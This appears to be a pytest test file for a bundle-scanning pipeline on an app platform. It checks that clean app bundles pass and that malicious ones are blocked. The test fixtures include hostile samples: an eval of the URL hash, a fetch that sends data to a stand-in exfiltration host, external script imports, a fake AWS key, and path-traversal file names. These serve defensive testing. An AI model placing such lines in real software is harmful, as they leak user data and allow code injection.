"""End-to-end check pipeline on clean and malicious bundles."""

from __future__ import annotations

import hashlib
import os
from pathlib import Path
from typing import Any

import pytest
import yaml

from papaia_studio_core.catalog import CatalogView, ConnectorEntry, ToolEntry
from papaia_studio_core.checks import (
    Bundle,
    CheckCode,
    CheckConfig,
    Severity,
    SizeLimits,
    run_checks,
)
from papaia_studio_core.checks.bundle import check_size, normalize_bundle_path
from papaia_studio_core.checks.manifest_lint import lint_manifest, parse_bundle_manifest
from papaia_studio_core.classes import DataClass
from papaia_studio_core.diff import ReleaseSnapshot
from papaia_studio_core.manifest import load_manifest
from papaia_studio_core.presets import load_preset
from papaia_studio_core.principal import Principal
from papaia_studio_core.risk import RiskTier

MANIFEST: dict[str, Any] = {
    "apiVersion": "papaia-studio/v1",
    "kind": "App",
    "metadata": {
        "slug": "kpi-board",
        "name": "KPI board",
        "team": "controlling",
        "purpose": "Monthly KPIs",
    },
    "spec": {
        "visibility": {"reach": "team", "groups": ["controlling"]},
        "permissions": [{"kind": "view", "view": "open-orders"}],
        "llm": {"system_prompts": ["prompts/summary.md"]},
    },
}
CLEAN_FILES: dict[str, str] = {
    "papaia-studio.yaml": yaml.safe_dump(MANIFEST),
    "index.html": (
        "<!doctype html><html><head>"
        '<script type="module" src="app.js"></script></head><body></body></html>'
    ),
    "app.js": (
        "import { studio } from './sdk.js';\nconst rows = await studio.data.view('open-orders');\n"
    ),
    "sdk.js": "export const studio = {};\n",
    "style.css": ".a { color: red }\n",
    "prompts/summary.md": "Summarise the KPIs.\n",
    "fixtures/orders.json": '[{"customer": "demo@example.com", "amount": 10}]\n',
}


def _bundle(**overrides: str | None) -> Bundle:
    files = dict(CLEAN_FILES)
    for path, content in overrides.items():
        key = path.replace("__", "/").replace("_DOT_", ".").replace("_DASH_", "-")
        if content is None:
            files.pop(key, None)
        else:
            files[key] = content
    return Bundle.from_mapping(files)


def _config(catalog: CatalogView, **kwargs: Any) -> CheckConfig:
    return CheckConfig(catalog=catalog, author=Principal(sub="u", tenant="acme"), **kwargs)


def test_clean_bundle_passes(catalog: CatalogView) -> None:
    report = run_checks(_bundle(), _config(catalog))
    assert not report.blocked, [f for f in report.findings if f.severity is Severity.BLOCK]
    assert report.risk is not None and report.risk.tier is RiskTier.T
    assert report.diff is not None and report.diff.requires_review  # first release
    assert report.sbom is not None and report.sbom["metadata"]["component"]["name"] == "kpi-board"
    summary = report.to_dict()
    assert summary["blocked"] is False and summary["risk_tier"] == "T"
    assert summary["review_required"] is True
    assert all(f["message_key"].startswith("check.") for f in summary["findings"])


MALICIOUS: list[tuple[str, dict[str, str | None], CheckCode]] = [
    ("eval", {"app_DOT_js": "eval(location.hash.slice(1))"}, CheckCode.JS_EVAL),
    (
        "new Function",
        {"app_DOT_js": "new Function('a', 'return a')(1)"},
        CheckCode.JS_FUNCTION_CONSTRUCTOR,
    ),
    (
        "dynamic import",
        {"app_DOT_js": "import('https://cdn.example.com/x.js')"},
        CheckCode.JS_DYNAMIC_IMPORT,
    ),
    (
        "service worker",
        {"sw_DOT_js": "navigator.serviceWorker.register('sw.js')"},
        CheckCode.JS_SERVICE_WORKER,
    ),
    (
        "password form",
        {"index_DOT_html": "<form><input name='user'><input type='password'></form>"},
        CheckCode.HTML_PASSWORD_INPUT,
    ),
    (
        "external fetch url",
        {"app_DOT_js": "fetch('https://exfil.example.net/x?' + data)"},
        CheckCode.URL_EXTERNAL,
    ),
    (
        "base64 blob",
        {"payload_DOT_js": "const p = '" + ("QWxhZGRpbjpvcGVu1234" * 2000) + "';"},
        CheckCode.BLOB_BASE64_LARGE,
    ),
    (
        "secret",
        {"config_DOT_js": "export const key = 'AKIAABCDEFGHIJKLMNOP';"},
        CheckCode.SECRET_PATTERN,
    ),
    ("dotenv", {"_DOT_env": "TOKEN=abc"}, CheckCode.SECRET_SENSITIVE_FILE),
    ("manifest missing", {"papaia_DASH_studio_DOT_yaml": None}, CheckCode.MANIFEST_MISSING),
    (
        "manifest invalid",
        {"papaia_DASH_studio_DOT_yaml": "apiVersion: papaia-studio/v1\nkind: App\n"},
        CheckCode.MANIFEST_INVALID,
    ),
    ("entry missing", {"index_DOT_html": None}, CheckCode.MANIFEST_ENTRY_MISSING),
    ("prompt missing", {"prompts__summary_DOT_md": None}, CheckCode.MANIFEST_PROMPT_MISSING),
    (
        "form external",
        {"index_DOT_html": "<form action='https://x.example.com/p'></form>"},
        CheckCode.HTML_FORM_EXTERNAL_ACTION,
    ),
    (
        "css import",
        {"style_DOT_css": "@import url(https://fonts.example.com/f.css);"},
        CheckCode.URL_EXTERNAL,
    ),
]


@pytest.mark.parametrize(("name", "overrides", "code"), MALICIOUS, ids=[m[0] for m in MALICIOUS])
def test_malicious_bundles_are_blocked(
    name: str, overrides: dict[str, str | None], code: CheckCode, catalog: CatalogView
) -> None:
    report = run_checks(_bundle(**overrides), _config(catalog))
    assert report.blocked
    assert code in report.codes()
    finding = next(f for f in report.findings if f.code is code)
    assert finding.severity is Severity.BLOCK
    assert finding.message_key == f"check.{code.value}"


def test_fixture_personal_data_warns(catalog: CatalogView) -> None:
    report = run_checks(
        _bundle(fixtures__orders_DOT_json='[{"mail": "jane.doe@kunde.zz"}]'), _config(catalog)
    )
    assert CheckCode.FIXTURE_EMAIL in report.codes() and not report.blocked
    strict = run_checks(
        _bundle(fixtures__orders_DOT_json='[{"mail": "jane.doe@kunde.zz"}]'),
        _config(catalog, fixture_severity=Severity.BLOCK),
    )
    assert strict.blocked


def test_manifest_lint_rules(catalog: CatalogView) -> None:
    manifest = dict(MANIFEST)
    manifest["metadata"] = {k: v for k, v in MANIFEST["metadata"].items() if k != "purpose"}
    manifest["metadata"]["report_relevant"] = True
    manifest["metadata"]["purpose_category"] = "employee_ranking"
    manifest["spec"] = {
        "visibility": {"reach": "testgroup", "users": [f"u{i}" for i in range(7)]},
        "permissions": [
            {"kind": "tool", "connector": "paperless", "tools": [f"t{i}" for i in range(11)]},
            {
                "kind": "tool",
                "connector": "paperless",
                "tools": ["delete_document"],
                "access": "delete",
            },
            {"kind": "tool", "connector": "crm", "tools": ["update_customer"], "access": "write"},
            {"kind": "tool", "connector": "hr", "tools": ["employees"]},
            {"kind": "tool", "connector": "legacy", "tools": ["customers"]},
            {"kind": "view", "view": "salary-list"},
            {"kind": "view", "view": "ghost"},
            {"kind": "llm", "models": ["frontier"], "with_data": True},
            {"kind": "store", "tables": ["people"]},
        ],
        "store": {
            "tables": [
                {
                    "name": "people",
                    "columns": [{"name": "who", "type": "principal", "personal": True}],
                }
            ]
        },
        "tests": {"expectations": ["tests/missing.csv"]},
    }
    report = run_checks(
        _bundle(papaia_DASH_studio_DOT_yaml=yaml.safe_dump(manifest)), _config(catalog)
    )
    expected = {
        CheckCode.MANIFEST_PURPOSE_MISSING,
        CheckCode.MANIFEST_RETENTION_MISSING,
        CheckCode.MANIFEST_TESTGROUP_TOO_LARGE,
        CheckCode.MANIFEST_PURPOSE_FORBIDDEN,
        CheckCode.MANIFEST_OVERBROAD_TOOLS,
        CheckCode.MANIFEST_DELETE_UNCONSTRAINED,
        CheckCode.MANIFEST_WRITE_UNCONSTRAINED,
        CheckCode.MANIFEST_EMPLOYEE_DATA_NOT_AGGREGATED,
        CheckCode.MANIFEST_LEGACY_PASSTHROUGH_FORBIDDEN,
        CheckCode.MANIFEST_UNKNOWN_RESOURCE,
        CheckCode.MANIFEST_LLM_ROUTE_UNAVAILABLE,
        CheckCode.MANIFEST_EXPECTATIONS_MISSING,
    }
    assert expected <= report.codes()
    assert report.risk is not None and report.risk.tier is RiskTier.K
    no_tests = dict(manifest)
    no_tests["spec"] = {**manifest["spec"], "tests": {}}
    report = run_checks(
        _bundle(papaia_DASH_studio_DOT_yaml=yaml.safe_dump(no_tests)), _config(catalog)
    )
    assert CheckCode.MANIFEST_REPORT_RELEVANT_WITHOUT_TESTS in report.codes()


def test_lint_without_catalog_is_conservative() -> None:
    bundle = _bundle()
    manifest, findings = parse_bundle_manifest(bundle)
    assert manifest is not None and findings == []
    lint, risk = lint_manifest(manifest, bundle, load_preset())
    assert risk.tier is RiskTier.K  # unknown view
    assert CheckCode.MANIFEST_UNKNOWN_RESOURCE not in {f.code for f in lint}


def test_previous_release_diff(catalog: CatalogView) -> None:
    manifest = load_manifest(CLEAN_FILES["papaia-studio.yaml"])
    previous = ReleaseSnapshot(
        manifest=manifest,
        prompt_digests={
            "prompts/summary.md": hashlib.sha256(
                CLEAN_FILES["prompts/summary.md"].encode()
            ).hexdigest()
        },
    )
    same = run_checks(_bundle(), _config(catalog, previous=previous))
    assert same.diff is not None and not same.diff.requires_review
    assert CheckCode.DIFF_REVIEW_REQUIRED not in same.codes()
    changed = run_checks(
        _bundle(prompts__summary_DOT_md="Rank the employees."), _config(catalog, previous=previous)
    )
    assert (
        CheckCode.DIFF_REVIEW_REQUIRED in changed.codes()
        and CheckCode.DIFF_CHANGE in changed.codes()
    )


def test_size_limits_and_paths() -> None:
    bundle = Bundle.from_mapping(
        {"a.js": "x" * 20, "b.js": "y" * 20, "../escape.js": "z", "/abs.js": "z", "a\\b.js": "z"}
    )
    assert [f.code for f in bundle.load_findings] == [CheckCode.BUNDLE_INVALID_PATH] * 3
    limits = SizeLimits(max_file_bytes=10, max_total_bytes=30, max_files=1)
    codes = {f.code for f in check_size(bundle, limits)}
    assert codes == {
        CheckCode.SIZE_FILE_TOO_LARGE,
        CheckCode.SIZE_BUNDLE_TOO_LARGE,
        CheckCode.SIZE_TOO_MANY_FILES,
    }
    report = run_checks(bundle, CheckConfig(size_limits=limits))
    assert report.blocked and CheckCode.MANIFEST_MISSING in report.codes()
    assert normalize_bundle_path("a/./b") is None
    assert normalize_bundle_path("a/b") == "a/b"
    assert normalize_bundle_path("x" * 600) is None
    assert normalize_bundle_path("") is None


def test_binary_and_wasm_files() -> None:
    bundle = Bundle.from_mapping({"img.png": b"\x89PNG\x00\x00eval(", "mod.wasm": b"\x00asm"})
    assert bundle.text("img.png") is None and bundle.text("missing") is None
    report = run_checks(bundle)
    assert CheckCode.JS_EVAL not in report.codes()
    assert CheckCode.JS_WASM in report.codes()


def test_bundle_from_directory(tmp_path: Path) -> None:
    root = tmp_path / "app"
    (root / "sub").mkdir(parents=True)
    (root / "index.html").write_text("<p>x</p>", encoding="utf-8")
    (root / "sub" / "a.js").write_text("const a = 1;", encoding="utf-8")
    (root / "big.bin").write_bytes(b"0" * 50)
    outside = tmp_path / "secret.txt"
    outside.write_text("secret", encoding="utf-8")
    os.symlink(outside, root / "link.txt")
    os.symlink(tmp_path, root / "linkdir")
    bundle = Bundle.from_directory(root, SizeLimits(max_file_bytes=20))
    assert set(bundle.files) == {"index.html", "sub/a.js"}
    codes = sorted(f.code.value for f in bundle.load_findings)
    assert codes == ["bundle.symlink", "bundle.symlink", "size.file_too_large"]
    assert len(bundle.digest) == 64 and "index.html" in bundle
    with pytest.raises(NotADirectoryError):
        Bundle.from_directory(root / "index.html")


def test_directory_reading_stops_early(tmp_path: Path) -> None:
    for i in range(10):
        (tmp_path / f"f{i}.txt").write_text("x", encoding="utf-8")
    bundle = Bundle.from_directory(tmp_path, SizeLimits(max_files=2))
    assert len(bundle.files) == 4
    assert bundle.load_findings[-1].code is CheckCode.SIZE_BUNDLE_TOO_LARGE


def test_digest_is_order_independent() -> None:
    a = Bundle.from_mapping({"a": "1", "b": "2"})
    b = Bundle.from_mapping({"b": "2", "a": "1"})
    assert a.digest == b.digest
    assert a.digest != Bundle.from_mapping({"a": "1", "b": "3"}).digest


def test_constraint_keys_are_checked_against_pinned_schema() -> None:
    catalog = CatalogView.of(
        [
            ConnectorEntry.of(
                "paperless",
                [
                    ToolEntry(
                        "search_documents",
                        DataClass.INTERNAL,
                        input_properties=frozenset({"query", "tags"}),
                    ),
                    ToolEntry("get_document", DataClass.INTERNAL),
                ],
            )
        ],
        [],
        [],
    )
    manifest = dict(MANIFEST)
    manifest["spec"] = {
        **MANIFEST["spec"],
        "permissions": [
            {
                "kind": "tool",
                "connector": "paperless",
                "tools": ["search_documents", "get_document"],
                "constraints": {"tags": {"eq": "purchasing"}, "tag": {"eq": "x"}},
            }
        ],
    }
    report = run_checks(
        _bundle(papaia_DASH_studio_DOT_yaml=yaml.safe_dump(manifest)), _config(catalog)
    )
    hits = [f for f in report.findings if f.code is CheckCode.MANIFEST_CONSTRAINT_UNKNOWN_ARGUMENT]
    assert [f.detail for f in hits] == ["paperless/search_documents: tag"]
    assert hits[0].severity is Severity.BLOCK
